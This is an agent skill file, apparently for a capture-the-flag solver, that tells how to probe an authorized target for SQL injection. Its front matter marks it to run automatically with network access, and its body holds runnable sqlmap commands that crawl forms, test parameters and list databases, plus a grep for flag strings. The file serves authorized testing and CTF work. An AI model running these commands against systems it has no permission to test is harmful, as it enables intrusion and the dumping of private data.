---
id: gap-web-sqli-probe
name: SQL injection probe
description: Probe an authorized target for union, error, boolean, and time-based SQL injection with sqlmap.
category: web
triggers: [sqli, sql injection, union, blind, error based, time based]
tools: [sqlmap, curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: advanced
depends_on: [web-category-overview, challenge-visible-error-based-sql-injection-93d111]
references: [skill:web-category-overview, skill:challenge-visible-error-based-sql-injection-93d111]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# SQL injection probe

Run read-only sqlmap discovery against the authorized target, then scan its
output for a flag or dumped data.

## Steps

### 1. Crawl and test parameters

```bash
sqlmap -u "{target}" --batch --level=2 --risk=1 --crawl=2 --forms \
  --output-dir="{workspace}/sqlmap" 2>&1 | tail -120
```

### 2. Scan sqlmap output

```bash
grep -RaoE 'flag\{[^}]+\}' "{workspace}/sqlmap" 2>/dev/null | head -40 || true
```

### 3. Inspect discovered databases and tables

```bash
sqlmap -u "{target}" --batch --dbs 2>&1 | tail -60
```

## Expected

Injectable parameters, database names, dumped rows, or the flag.
